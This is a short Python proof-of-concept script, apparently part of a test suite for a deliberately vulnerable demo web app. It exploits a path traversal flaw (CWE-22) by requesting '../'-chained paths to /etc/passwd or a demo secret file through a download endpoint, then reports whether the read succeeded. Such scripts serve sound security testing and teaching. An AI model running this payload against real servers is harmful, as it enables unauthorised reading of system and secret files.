"""PoC V06 - Path Traversal (CWE-22). Read a file outside the downloads dir."""
import os
import sys
from urllib.parse import quote

import requests

BASE = os.environ.get("BASE_URL", "http://127.0.0.1:5000")


def run(base: str = BASE) -> bool:
    if os.name == "posix":
        traversal, label, marker = "../" * 8 + "etc/passwd", "/etc/passwd", "root:"
    else:
        # Windows has no /etc/passwd: escape files/ towards the demo secret instead.
        traversal, label, marker = "../secret_internal.txt", "secret_internal.txt", "INTERNAL_FILE_DISCLOSED"
    url = f"{base}/api/download?file={quote(traversal)}"
    print(f"[V06] GET {url}")
    r = requests.get(url, timeout=5)
    first = r.text.splitlines()[0] if r.text else ""
    print(f"[V06] {label} first line: {first}")
    ok = r.status_code == 200 and marker in r.text
    print(f"[V06] RESULT: {'VULNERABLE - arbitrary file read' if ok else 'blocked'}")
    return ok


if __name__ == "__main__":
    sys.exit(0 if run() else 1)
